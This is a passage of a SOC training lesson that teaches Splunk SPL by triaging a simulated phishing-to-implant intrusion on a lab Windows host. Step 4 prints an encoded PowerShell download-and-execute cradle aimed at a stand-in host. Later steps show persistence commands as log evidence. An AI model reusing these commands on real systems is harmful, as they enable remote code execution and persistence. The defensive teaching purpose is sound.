# Lesson 03 - Splunk SPL: triage one alert into a full incident

You start from a single alert and, using only Splunk, rebuild the whole intrusion on the Windows side:
initial access, execution, persistence, command and control, privilege escalation, credential theft,
lateral movement, staging, exfiltration and clean-up. On the way you learn the SPL commands you will
use every day.

## What you'll learn

- Two Splunk gotchas that silently break searches: config precedence (`props.conf`) and `OR`-before-`AND`
- How to use the lab's macros and lookups to search and enrich faster
- How to decide whether an alert is a true positive, and how to scope it
- The everyday SPL commands: `search`, `table`, `stats`, `eval`, `where`, `sort`, `streamstats`, `lookup`,
  `inputlookup`, `rest`, subsearches
- How to turn many searches into one timeline mapped to MITRE ATT&CK

## Tools

- Splunk Search & Reporting, http://localhost:8000 (`admin` / `SocLab!2026`), time picker **All time**
- Macros `` `sysmon` ``, `` `winsec` ``, `` `winsys` ``, `` `zeek(conn)` ``, `` `email` ``,
  `` `ti_match(field)` ``, `` `asset_enrich(field)` ``
- Lookups `soclab_threat_intel`, `soclab_assets`, `soclab_identities`
- PowerShell in `$HOME\soc-lab` (decoding, and one look inside the Splunk container)
- Docs: [SPL search reference](https://docs.splunk.com/Documentation/Splunk/latest/SearchReference/WhatsInThisManual) ·
  [MITRE ATT&CK](https://attack.mitre.org/) · the lab's [SPL cheat sheet](../docs/cheatsheets/spl.md)

## Time

2-3 hours

## Before you start

1. In PowerShell, go to the lab folder and start the lesson:

   ```powershell
   cd $HOME\soc-lab
   .\lab lesson start 03
   ```

   It starts only the services this lesson needs (Splunk) and stops the others, prepares the lesson's
   data, and prints **Ready** with the URLs. Wait for **Ready**.

2. Check: `.\lab status` should list `soclab-splunk` as `Up ... (healthy)`.

3. Open http://localhost:8000, log in, **Apps → Search & Reporting**, time picker **All time**. Every
   `spl` block below is pasted into that search bar. In the example outputs, the date in `_time` may
   differ from yours; the **times of day (UTC)** are what matter and they are identical.

4. **Your alert.** This is what landed in the queue:

   > **SOC Lab - Office Application Spawning a Shell or Script Host** · severity high · host WS-FIN-07
   > ParentImage `...\Office16\EXCEL.EXE` → Image `C:\Windows\System32\cmd.exe`

   Your job: decide whether it is real, scope it, and write the timeline. Lesson 02 already showed you
   some pieces; now you connect them.

## New words

| Word | Meaning |
|---|---|
| **Triage** | Deciding quickly whether an alert is real and how bad it is. |
| **True / false positive** | The alert is about real malicious activity / about something harmless. |
| **Scoping** | Finding everything the attacker touched: hosts, accounts, data. |
| **IOC** | Indicator of compromise: a domain, IP or file hash linked to an attack. |
| **Threat intel (TI)** | A list of known-bad IOCs from partners or feeds. Here: the `soclab_threat_intel` lookup. |
| **Lookup** | A table (CSV) Splunk can join to events, e.g. to add the owner of an IP. |
| **C2** | Command and control: the attacker's server that the implant talks to. |
| **Beacon** | The implant's regular "check-in" connection to the C2. **Jitter** = random variation of its interval. |
| **LSASS** | The Windows process that holds credentials in memory. Dumping it steals passwords and hashes. |
| **Lateral movement** | Moving from one compromised machine to another. |
| **Exfiltration** | Sending stolen data out of the network. |
| **MITRE ATT&CK** | A public catalogue of attacker techniques with IDs, e.g. T1059.001 = PowerShell. |
| **props.conf** | Splunk's config file that controls how fields are extracted from events. |

---

### Step 1 - Gotcha 1: which config wins (props precedence)

**The idea.** Splunk pulls fields out of events at search time according to `props.conf`. Settings can
be attached to a **sourcetype** (`[sysmon:json]`) or to a **source** (`[source::WinEventLog...]`), and
**`source::` stanzas beat sourcetype stanzas**. Splunk's own default config contains
`[source::WinEventLog...]` with `KV_MODE=none` (meant for old text event logs): "extract no fields".
The lab's Windows events have sources that start with `WinEventLog`, so that default would switch off
JSON field extraction for them - and searches like `` `winsec` EventID=4720 `` would return nothing.

**What we're going to do.** Check the events' source, then ask Splunk which `KV_MODE` is active, and
look at the default that the lab overrides.

**Do it.** In Splunk (**All time**), run each search:

```spl
index=sysmon | head 1 | table index sourcetype source
```
<!-- expect: sysmon:json; WinEventLog:Microsoft-Windows-Sysmon/Operational -->

```spl
| rest splunk_server=local /servicesNS/nobody/soclab/configs/conf-props
| search title="source::WinEventLog..." OR title="sysmon:json"
| table title eai:acl.app KV_MODE
```
<!-- expect: source::WinEventLog...; json; soclab -->

Then, in PowerShell (in `$HOME\soc-lab`), look inside the Splunk container at Splunk's
built-in default and at the merged result:

```powershell
docker exec soclab-splunk grep -A2 "^\[source::WinEventLog" /opt/splunk/etc/system/default/props.conf
docker exec -u splunk soclab-splunk /opt/splunk/bin/splunk btool props list "source::WinEventLog..." --debug | Select-String "KV_MODE|REPORT-MESSAGE|\[source"
```

**What you should see.**

```text
index   sourcetype   source
sysmon  sysmon:json  WinEventLog:Microsoft-Windows-Sysmon/Operational

title                   eai:acl.app  KV_MODE
source::WinEventLog...  soclab       json
sysmon:json             soclab       json

[source::WinEventLog...]
REPORT-MESSAGE = wel-message, wel-eq-kv, wel-col-kv
KV_MODE=none

/opt/splunk/etc/apps/soclab/default/props.conf [source::WinEventLog...]
/opt/splunk/etc/apps/soclab/default/props.conf KV_MODE = json
/opt/splunk/etc/apps/soclab/default/props.conf REPORT-MESSAGE =
```

**What just happened.** Even the Sysmon events have a source starting with `WinEventLog`
(`WinEventLog:Microsoft-Windows-Sysmon/Operational`), so both Sysmon and Security events match
`[source::WinEventLog...]` (the `...` means "anything after"). Splunk's
`system/default/props.conf` sets `KV_MODE=none` there, which would beat `KV_MODE = json` in
`[sysmon:json]`: no JSON fields, `EventID=4720` matches nothing.

The lab app overrides the **same `source::` stanza** with `KV_MODE = json` and an empty `REPORT-MESSAGE`
(in `stacks/splunk/apps/soclab/default/props.conf`). App settings beat `system/default`, so the `rest`
search and `btool --debug` both show the active value is `json`, coming from the `soclab` app.

When fields "disappear" in Splunk, check precedence with `btool ... --debug`: it prints which file
each active setting comes from. That is how this bug was found while building the lab.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `\| head 1 \| table index sourcetype source` | Take one event and show where it came from. |
| `\| rest splunk_server=local <endpoint>` | Read Splunk's own REST API from a search. The endpoint here is `/servicesNS/nobody/soclab/configs/conf-props` = props.conf as the soclab app sees it. |
| `search title="..." OR title="..."` | Keep the two stanzas we care about. |
| `eai:acl.app` | Which app the setting comes from. |
| `docker exec soclab-splunk <command>` | Run a command inside the Splunk container. |
| `grep -A2 "^\[source::WinEventLog"` | Print the stanza header and the 2 lines after it. |
| `-u splunk ... btool props list "<stanza>" --debug` | Show the merged settings of one stanza and the file each comes from. |
| `\| Select-String "KV_MODE\|REPORT-MESSAGE\|\[source"` | PowerShell: keep only the interesting lines. |

**How this leads to the next step.** Fields work. The second gotcha isn't in the config but in the
search language itself.

---

### Step 2 - Gotcha 2: OR binds tighter than AND

**The idea.** In SPL, two terms side by side are joined by an invisible `AND`. In most programming
languages `AND` is evaluated before `OR`. **In SPL it is the other way round: `OR` is evaluated before
the implicit `AND`.** Mixing them without parentheses can silently give you a different result.

**What we're going to do.** Predict, then run, a search that mixes `OR` and the implicit `AND`, and
compare it with the other possible reading.

**Do it.** Before running it, predict: does this return EventID 3 from *every* host, or only from
SRV-FILE-01? In Splunk (**All time**):

```spl
index=sysmon EventID=3 OR EventID=22 Computer="SRV-FILE-01*" | stats count by Computer EventID
```
<!-- expect: SRV-FILE-01.meridian.local; 636 -->

Now the reading a programmer would expect, written out with parentheses:

```spl
index=sysmon EventID=3 OR (EventID=22 Computer="SRV-FILE-01*") | stats count by EventID
```
<!-- expect: 946; 636 -->

**What you should see.**

```text
Computer                    EventID  count
SRV-FILE-01.meridian.local  22       636
SRV-FILE-01.meridian.local  3        1

EventID  count
22       636
3        946
```

**What just happened.** The first search returns **only SRV-FILE-01** rows. Splunk read it as
`(EventID=3 OR EventID=22) AND Computer="SRV-FILE-01*"`: the `OR` was grouped first, then the host
filter applied to both. The second search shows the "AND first" reading: all **946** network events from
every host plus the 636 DNS queries from SRV-FILE-01.

Neither is wrong; they answer different questions. The rule: **whenever you mix `OR` with other terms,
use parentheses** so you (and the next analyst) don't have to remember precedence:
`index=sysmon (EventID=3 OR EventID=22) Computer="SRV-FILE-01*"`.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `EventID=3 OR EventID=22` | Either event type. In SPL this pair is grouped first. |
| `Computer="SRV-FILE-01*"` (next to it) | Implicit `AND`: applied after the `OR` group. |
| `( ... )` | Force your own grouping. |
| `stats count by Computer EventID` | One row per host and event type. |

**How this leads to the next step.** You'll write many searches today. Macros save typing and avoid
mistakes - see what the lab gives you.

---

### Step 3 - Macros: saved pieces of SPL

**The idea.** A **macro** is saved SPL that you insert with backticks. `` `sysmon` `` expands to
`index=sysmon sourcetype="sysmon:json"`. Some take an argument in brackets: `` `zeek(conn)` `` puts
`conn` into the definition. Macros keep searches short and consistent across the team.

**What we're going to do.** List the lab's macros and their definitions.

**Do it.** In Splunk (**All time**):

```spl
| rest splunk_server=local /servicesNS/nobody/soclab/admin/macros
| search title IN ("sysmon", "winsec", "winsys", "zeek(1)", "email", "ti_match(1)", "asset_enrich(1)")
| table title args definition
```
<!-- expect: index=sysmon; index=email; soclab_threat_intel; soclab_assets -->

**What you should see.**

```text
title            args   definition
asset_enrich(1)  field  lookup soclab_assets ip AS $field$ OUTPUTNEW host AS asset_host owner AS asset_owner role AS asset_role criticality AS asset_criticality
email                   index=email sourcetype="ms:o365:reporting:messagetrace"
sysmon                  index=sysmon sourcetype="sysmon:json"
ti_match(1)      field  lookup soclab_threat_intel indicator AS $field$ OUTPUTNEW threat AS ti_threat confidence AS ti_confidence type AS ti_type
winsec                  index=wineventlog source="WinEventLog:Security"
winsys                  index=wineventlog source="WinEventLog:System"
zeek(1)          log    index=zeek sourcetype="zeek:$log$"
```

**What just happened.** Two kinds of macros:

- **Search macros** pick the data: `` `sysmon` ``, `` `winsec` `` (Security log), `` `winsys` `` (System
  log), `` `email` `` (Microsoft 365 message trace), `` `zeek(conn)` `` (Zeek connection log; also
  `` `zeek(dns)` ``, `` `zeek(http)` ``...).
- **Enrichment macros** add fields from a lookup. `` | `ti_match(QueryName)` `` looks the value of
  `QueryName` up in the threat-intel list and adds `ti_threat`, `ti_confidence`, `ti_type` when it is
  known-bad. `` | `asset_enrich(src_ip)` `` adds `asset_host`, `asset_owner`, `asset_role`,
  `asset_criticality` for an internal IP. `$field$` is replaced by whatever you put in the brackets.

In the search bar, put the cursor in a search and press **Ctrl+Shift+E** to see it with every macro
expanded. The `(1)` in a title means "takes one argument".

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `\| rest ... /servicesNS/nobody/soclab/admin/macros` | Read the macro definitions of the soclab app. |
| `title IN (...)` | Keep the seven macros this lesson uses. |
| `args` | The argument name(s) a macro takes. |
| `definition` | The SPL the macro expands to. |

**How this leads to the next step.** Tools ready. Back to the alert: is it real?

---

### Step 4 - Is the alert real?

**The idea.** Triage starts with the raw event behind the alert: when, where, who, and exactly what ran.
Then decide true or false positive, and write *why* in two sentences.

**What we're going to do.** Show the alert's event, decode its command, and decide.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
| table _time Computer User CommandLine
```
<!-- expect: j.harlow; WS-FIN-07.meridian.local; -enc -->

Then decode the base64 after `-enc`, in PowerShell (any folder):

```powershell
$b64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AZAByAG8AcAB6AG8AbgBlAC0AcwBoAGEAcgBlAC4AdABlAHMAdAAvAGEALgBwAHMAMQAnACkA'
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))
```

**What you should see.**

```text
_time                          Computer                  User               CommandLine
2026-12-09T09:31:40.000+00:00  WS-FIN-07.meridian.local  MERIDIAN\j.harlow  C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi...

IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')
```

**What just happened.** At **09:31:40** on **WS-FIN-07**, as **MERIDIAN\j.harlow**, Excel started
`cmd.exe /c powershell -nop -w hidden -enc ...`: PowerShell with no profile (`-nop`), a hidden window
(`-w hidden`) and an encoded command. Decoded (base64 of UTF-16LE, see lesson 02 step 9) it downloads a
script from the internet and runs it in memory.

**Verdict: true positive.** A spreadsheet started a hidden PowerShell that downloads and executes a
script from the internet. No business workflow at Meridian does that.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `` `sysmon` EventID=1 `` | Sysmon process creation. |
| `ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"` | Excel started cmd.exe (exactly the alert's condition). |
| `table _time Computer User CommandLine` | When, where, who, what. |
| `[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))` | Base64 → bytes → UTF-16LE text. |

**How this leads to the next step.** One malicious command is confirmed. What happened in the seconds
right after it on that host?

---

### Step 5 - The first two minutes on WS-FIN-07

**The idea.** After confirming an alert, look at *everything* on the host in a short window around it,
across event types. One combined table tells the story far faster than separate searches. Because the
scenario date changes when the lab regenerates, filter on the **time of day** instead of a date.

**What we're going to do.** Build one table of Sysmon events 1, 11, 13 and 22 on WS-FIN-07 between
09:31:00 and 09:32:10, with a single `what` column.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` Computer="WS-FIN-07*" (EventID=1 OR EventID=11 OR EventID=13 OR EventID=22)
| eval tod=strftime(_time, "%H:%M:%S")
| where tod>="09:31:00" AND tod<="09:32:10"
| eval what=coalesce(CommandLine, TargetFilename, TargetObject, QueryName)
| table tod EventID Image what
| sort tod
```
<!-- expect: Q4_Payroll_Adjustment.xlsm; files.dropzone-share.test; TeamsUpdater; schtasks.exe; msteamsupd.exe -->

**What you should see.** (Long values shortened.)

```text
tod       EventID  Image                    what
09:31:18  11       ...\Office16\OUTLOOK.EXE  C:\Users\j.harlow\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\8XK2QJ4M\Q4_Payroll_Adjustment.xlsm
09:31:22  1        ...\Office16\EXCEL.EXE    "...\EXCEL.EXE" "C:\Users\j.harlow\...\Content.Outlook\8XK2QJ4M\Q4_Payroll_Adjustment.xlsm"
09:31:40  1        ...\powershell.exe        powershell  -nop -w hidden -enc SQBFAFgA...
09:31:40  1        C:\Windows\System32\cmd.exe  C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...
09:31:43  22       ...\powershell.exe        files.dropzone-share.test
09:31:47  11       ...\powershell.exe        C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe
09:31:52  13       ...\powershell.exe        HKU\S-1-5-21-3623811015-3361044348-30300820-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\TeamsUpdater
09:31:55  1        C:\Windows\System32\schtasks.exe  "C:\Windows\system32\schtasks.exe" /create /tn "\Microsoft\Windows\OneDriveSync Health" /tr ...msteamsupd.exe /sc onlogon /rl limited /f
09:32:03  1        ...\update\msteamsupd.exe  "C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe"
09:32:05  22       ...\update\msteamsupd.exe  sync.cloudmetrics-api.test
```

**What just happened.** Ten rows, 47 seconds, the whole initial compromise:

| tod | ID | Meaning |
|---|---|---|
| 09:31:18 | 11 | OUTLOOK.EXE saves `Q4_Payroll_Adjustment.xlsm` to its attachment cache: the user opened an attachment |
| 09:31:22 | 1 | EXCEL.EXE opens that file |
| 09:31:40 | 1 | Excel (the macro) starts `cmd.exe /c powershell ... -enc` |
| 09:31:40 | 1 | cmd starts hidden, encoded PowerShell |
| 09:31:43 | 22 | PowerShell resolves `files.dropzone-share.test` |
| 09:31:47 | 11 | PowerShell writes `...\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe` |
| 09:31:52 | 13 | PowerShell adds Run value `TeamsUpdater` |
| 09:31:55 | 1 | schtasks.exe creates task `\Microsoft\Windows\OneDriveSync Health` |
| 09:32:03 | 1 | PowerShell starts `msteamsupd.exe` |
| 09:32:05 | 22 | msteamsupd.exe resolves `sync.cloudmetrics-api.test` (C2) |

(The two 09:31:40 rows have the same second, so their order can swap.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `(EventID=1 OR EventID=11 OR ...)` | Four event types, in parentheses (step 2). |
| `eval tod=strftime(_time, "%H:%M:%S")` | New field `tod`: the time of day as text, e.g. `09:31:40`. |
| `where tod>="09:31:00" AND tod<="09:32:10"` | Keep the window. Text comparison works because the format is fixed-width. |
| `eval what=coalesce(A, B, C, D)` | `coalesce` returns the first field that exists: each event type has a different "what" field. |
| `table tod EventID Image what` | The four columns. |
| `sort tod` | Oldest first. |

**How this leads to the next step.** The first row is Outlook saving an attachment. Where did the email
come from, and who else received it?

---

### Step 6 - Where did the document come from?

**The idea.** Finding patient zero is not the end of scoping. A phishing email usually goes to several
people. Every recipient who got it in their inbox is still at risk until the email is purged.

**What we're going to do.** Confirm the file Outlook saved, then find the email in the message trace:
sender, sender IP, subject, attachment hash, recipients, and delivery status.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=11 TargetFilename="*Content.Outlook*" | table _time Computer Image TargetFilename
```
<!-- expect: OUTLOOK.EXE; Q4_Payroll_Adjustment.xlsm -->

```spl
`email` "AttachmentNames{}"="*.xlsm"
| rename "AttachmentNames{}" AS attachment "AttachmentSHA256{}" AS sha256
| stats count values(RecipientAddress) AS recipients values(Status) AS status by SenderAddress FromIP Subject attachment sha256
```
<!-- expect: payroll-notice@meridian-freight-hr.test; 198.51.100.140; f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0; l.moreau -->

```spl
`email` SenderAddress="payroll-notice@meridian-freight-hr.test" | stats count by Status DeliveryLocation
```
<!-- expect: Delivered; FilteredAsSpam; Junk folder -->

The counts don't say *who* is where. One row per recipient does:

```spl
`email` SenderAddress="payroll-notice@meridian-freight-hr.test"
| table RecipientAddress Status DeliveryLocation
| sort RecipientAddress
```
<!-- expect: l.moreau@meridianfreight.com; FilteredAsSpam; s.ibrahim@meridianfreight.com -->

**What you should see.**

```text
_time                          Computer                  Image                     TargetFilename
2026-12-09T09:31:18.000+00:00  WS-FIN-07.meridian.local  ...\Office16\OUTLOOK.EXE  C:\Users\j.harlow\...\Content.Outlook\8XK2QJ4M\Q4_Payroll_Adjustment.xlsm

SenderAddress                            FromIP          Subject                                                        attachment                  sha256            count  recipients                                                                                                                                  status
payroll-notice@meridian-freight-hr.test  198.51.100.140  ACTION REQUIRED: Q4 Payroll Adjustment - review before Friday  Q4_Payroll_Adjustment.xlsm  f709218d3ab6...  5      d.whitfield@..., j.harlow@..., l.moreau@..., p.nakamura@..., s.ibrahim@meridianfreight.com  Delivered, FilteredAsSpam

Status          DeliveryLocation  count
Delivered       Inbox             4
FilteredAsSpam  Junk folder       1

RecipientAddress                 Status          DeliveryLocation
d.whitfield@meridianfreight.com  Delivered       Inbox
j.harlow@meridianfreight.com     Delivered       Inbox
l.moreau@meridianfreight.com     FilteredAsSpam  Junk folder
p.nakamura@meridianfreight.com   Delivered       Inbox
s.ibrahim@meridianfreight.com    Delivered       Inbox
```

**What just happened.**

- Sender `payroll-notice@meridian-freight-hr.test`: a **look-alike domain** (`meridian-freight-hr`, not
  `meridianfreight.com`), sent from **198.51.100.140** at **09:12:07**.
- Subject "ACTION REQUIRED: Q4 Payroll Adjustment - review before Friday", attachment
  `Q4_Payroll_Adjustment.xlsm` (`.xlsm` = Excel *with macros*), SHA256
  `f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0`.
- **5 finance recipients** (the `recipients` column of the second search): j.harlow, p.nakamura,
  d.whitfield, s.ibrahim (**4 in the Inbox**) and l.moreau (Junk folder). The third search only counts
  them; the fourth shows who is where. That per-person list is what you hand to the email team, so they
  can purge the message from those exact mailboxes.

The other three inbox recipients are still at risk until the email is purged: scoping is not finished
when you find patient zero.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `TargetFilename="*Content.Outlook*"` | Files Outlook saves when you open an attachment. |
| `"AttachmentNames{}"` | JSON arrays become field names ending in `{}`. Quote them because of the braces. |
| `rename "X{}" AS attachment` | Give the array fields simple names. |
| `values(RecipientAddress) AS recipients` | The list of distinct recipients. |
| `by SenderAddress FromIP Subject attachment sha256` | One row per distinct email. |
| `stats count by Status DeliveryLocation` | Where the copies ended up (counts only). |
| `table RecipientAddress Status DeliveryLocation` | One row per recipient: who got it, and where it landed. |

**How this leads to the next step.** The macro downloaded `a.ps1` from one domain and the implant
called another. Are those domains, and the implant's hash, known to threat intel?

---

### Step 7 - The payload, and what threat intel knows

**The idea.** Matching your IOCs against threat intel turns "suspicious" into "known attack tool" in
seconds, and gives you a name to search for. The lab's TI list is a lookup; the `ti_match` macro joins it
to any field.

**What we're going to do.** Match every DNS query against TI, get the implant's hash, and check the TI
list for it.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=22 | `ti_match(QueryName)` | where isnotnull(ti_threat)
| stats count min(_time) AS first by Computer Image QueryName ti_threat
| eval first=strftime(first, "%H:%M:%S")
```
<!-- expect: files.dropzone-share.test; QuillBeacon stager; sync.cloudmetrics-api.test; QuillBeacon C2 -->

```spl
`sysmon` EventID=1 Image="*\\msteamsupd.exe" | stats values(sha256) AS sha256 values(IntegrityLevel) AS integrity by Computer Image
```
<!-- expect: 88A8CCCF1402DE2ACCC7FF68C028B073E5D2357421D20F83A95CE9C17A372987 -->

```spl
| inputlookup soclab_threat_intel | search type=sha256 | table indicator threat confidence source
```
<!-- expect: 88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987; QuillBeacon implant -->

**What you should see.**

```text
Computer                  Image                     QueryName                   ti_threat           count  first
WS-FIN-07.meridian.local  ...\update\msteamsupd.exe  sync.cloudmetrics-api.test  QuillBeacon C2      158    09:32:05
WS-FIN-07.meridian.local  ...\powershell.exe         files.dropzone-share.test   QuillBeacon stager  1      09:31:43

Computer                  Image                                                                    sha256                                                            integrity
WS-FIN-07.meridian.local  C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe  88A8CCCF1402DE2ACCC7FF68C028B073E5D2357421D20F83A95CE9C17A372987  High, Medium

indicator                                                         threat               confidence  source
88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987  QuillBeacon implant  95          PartnerCERT
4c1f6e1f5d2a5f2b8f0d5f0c1f6a7b3e9d2c8e1f0a4b6c7d8e9f0a1b2c3d4e5f  Ransomware loader    75          PartnerCERT
```

**What just happened.** `files.dropzone-share.test` (203.0.113.80) served `a.ps1`: TI calls it the
**QuillBeacon stager**. `a.ps1` wrote `msteamsupd.exe` to `C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\`,
SHA256 `88a8cccf1402de2accc7ff68c028b073e5d2357421d20f83a95ce9c17a372987` = **QuillBeacon implant**
(PartnerCERT, confidence 95). Its domain `sync.cloudmetrics-api.test` is **QuillBeacon C2**. Sysmon
prints hashes in upper case and the TI list has lower case; the lookup is case-insensitive.

Note `integrity`: the implant ran at **Medium** and later at **High**. Step 12 explains how.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `` \| `ti_match(QueryName)` `` | Look each `QueryName` up in `soclab_threat_intel`; add `ti_threat` etc. on a match. |
| `where isnotnull(ti_threat)` | Keep only matches. |
| `min(_time) AS first` + `eval first=strftime(...)` | First time seen, shown as time of day. |
| `values(sha256)` | `sha256` is a field the lab app cuts out of Sysmon's `Hashes`. |
| `\| inputlookup soclab_threat_intel` | Read the whole lookup table as if it were events. |
| `search type=sha256` | Keep file-hash indicators. |

**How this leads to the next step.** An implant usually makes sure it survives a reboot. You saw hints
in step 5; now confirm both persistence mechanisms.

---

### Step 8 - Persistence

**The idea.** Persistence = how malware restarts after a reboot or logoff. Find *every* mechanism:
remove one and miss the other, and the attacker is back tomorrow.

**What we're going to do.** Find registry values pointing at the implant, and the Security event that
confirms the scheduled task.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=13 Details="*msteamsupd.exe" | table _time Image TargetObject Details
```
<!-- expect: TeamsUpdater -->

```spl
`winsec` EventID=4698 | table _time Computer SubjectUserName TaskName
```
<!-- expect: OneDriveSync Health; j.harlow -->

**What you should see.**

```text
_time                          Image                     TargetObject                                                                                             Details
2026-12-09T10:10:20.000+00:00  ...\update\msteamsupd.exe HKU\S-1-5-21-...-1104_Classes\ms-settings\Shell\Open\command\(Default)                                  C:\Users\j.harlow\...\msteamsupd.exe
2026-12-09T09:31:52.000+00:00  ...\powershell.exe        HKU\S-1-5-21-3623811015-3361044348-30300820-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\TeamsUpdater  C:\Users\j.harlow\...\msteamsupd.exe

_time                          Computer                  SubjectUserName  TaskName
2026-12-09T09:31:56.000+00:00  WS-FIN-07.meridian.local  j.harlow         \Microsoft\Windows\OneDriveSync Health
```

**What just happened.** Two persistence mechanisms:

1. **Run key** `HKU\S-1-5-21-...-1104\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\TeamsUpdater` → the
   implant (ATT&CK **T1547.001** Registry Run Keys).
2. **Scheduled task** `\Microsoft\Windows\OneDriveSync Health`, trigger *on logon*, created by schtasks
   at 09:31:55 and confirmed by Security **4698** at 09:31:56 (**T1053.005** Scheduled Task). Names that
   imitate Microsoft products are a classic way to hide.

The other registry row (`ms-settings\Shell\Open\command` at 10:10:20) is not persistence: it is a
privilege-escalation trick. Step 12 covers it.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `EventID=13 Details="*msteamsupd.exe"` | Registry values whose data ends with the implant's name. |
| `TargetObject` | The full registry path of the value. |
| `` `winsec` EventID=4698 `` | "A scheduled task was created" in the Security log. |
| `TaskName` | The task's path and name. |

**How this leads to the next step.** The implant is installed. What is it doing on the network?

---

### Step 9 - C2: who talks to whom, and from which machine

**The idea.** An implant must talk to its C2 server to receive commands. Summarising its connections
(destination, count, first and last time) shows how long the attacker had access. Enriching the source
IP with the asset list tells you whose machine it is without memorising IPs.

**What we're going to do.** Summarise the implant's network connections in Sysmon, then cross-check
with the network sensor (Zeek) and enrich with `asset_enrich`.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=3 Image="*\\msteamsupd.exe"
| stats count min(_time) AS first max(_time) AS last by DestinationIp DestinationHostname DestinationPort
| eval first=strftime(first, "%H:%M:%S"), last=strftime(last, "%H:%M:%S")
```
<!-- expect: 203.0.113.66; sync.cloudmetrics-api.test; 867 -->

```spl
`zeek(conn)` id.resp_h=203.0.113.66
| stats count sum(orig_bytes) AS bytes_out by id.orig_h
| `asset_enrich(id.orig_h)`
| table id.orig_h asset_host asset_owner asset_criticality count bytes_out
```
<!-- expect: 10.10.20.57; WS-FIN-07; j.harlow; 867 -->

**What you should see.**

```text
DestinationIp  DestinationHostname         DestinationPort  count  first     last
10.10.10.10    -                           445              1      13:15:02  13:15:02
203.0.113.66   sync.cloudmetrics-api.test  80               867    09:32:05  23:58:13

id.orig_h    asset_host  asset_owner  asset_criticality  count  bytes_out
10.10.20.57  WS-FIN-07   j.harlow     medium             867    3476199
```

**What just happened.** `msteamsupd.exe` → `sync.cloudmetrics-api.test` / **203.0.113.66** on port 80,
**867 connections from 09:32:05 until 23:58:13**: the attacker had a live channel all day. The network
sensor agrees: Zeek saw the same 867 connections from 10.10.20.57, which the asset list resolves to
**WS-FIN-07, owner j.harlow**. 3,476,199 bytes (about 3.5 MB) left the network in total - step 13 shows
where most of it went.

The second destination, `10.10.10.10:445` (DC01, SMB) at 13:15:02, is the implant reaching the domain
controller; it reappears in the final timeline.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `EventID=3 Image="*\\msteamsupd.exe"` | Network connections made by the implant. |
| `min(_time) AS first max(_time) AS last` | First and last connection. |
| `eval first=strftime(first, ...), last=...` | Two conversions in one `eval`, separated by a comma. |
| `` `zeek(conn)` `` | Zeek connection log: `index=zeek sourcetype="zeek:conn"`. |
| `id.resp_h=203.0.113.66` | Zeek's field for the responder (destination) IP. |
| `sum(orig_bytes) AS bytes_out` | Total bytes sent by the originator (the internal host). |
| `` \| `asset_enrich(id.orig_h)` `` | Look the source IP up in `soclab_assets`; add host, owner, role, criticality. |

**How this leads to the next step.** 867 connections over 14 hours: are they regular? Regular timing
is the fingerprint of a beacon.

---

### Step 10 - Beacon timing with streamstats

**The idea.** A beacon checks in every N seconds, often with random **jitter** so it isn't perfectly
regular. Compute the gap between consecutive connections, then its average and standard deviation. A
small standard deviation relative to the average means "machine-like regularity".

**What we're going to do.** Compute the interval between each pair of C2 connections and summarise.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=3 Image="*\\msteamsupd.exe" DestinationIp="203.0.113.66"
| sort 0 _time
| streamstats current=f last(_time) AS prev
| eval delta=_time-prev
| stats count avg(delta) AS avg_s stdev(delta) AS stdev_s min(delta) AS min_s max(delta) AS max_s
```
<!-- expect: 867 -->

**What you should see.**

```text
count  avg_s              stdev_s            min_s   max_s
867    60.00983256363153  3.999461815144121  14.619  65.991
```

**What just happened.** Average interval **~60 s**, standard deviation **~4 s**: a 60-second beacon
with about **±10 % jitter**: apart from four short gaps, every interval lies between 54.0 and 66.0 s. The
short gaps (32.6 s and 33.0 s at 10:16-10:17, 45.5 s and 14.6 s at 10:36-10:37) are extra connections for
the large upload (step 13) and a tool download (step 14), not the beacon rhythm; that is where `min_s`
14.619 comes from. Malware adds jitter to avoid perfectly regular
timing, but the low standard deviation still gives it away. Human browsing never looks like this.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
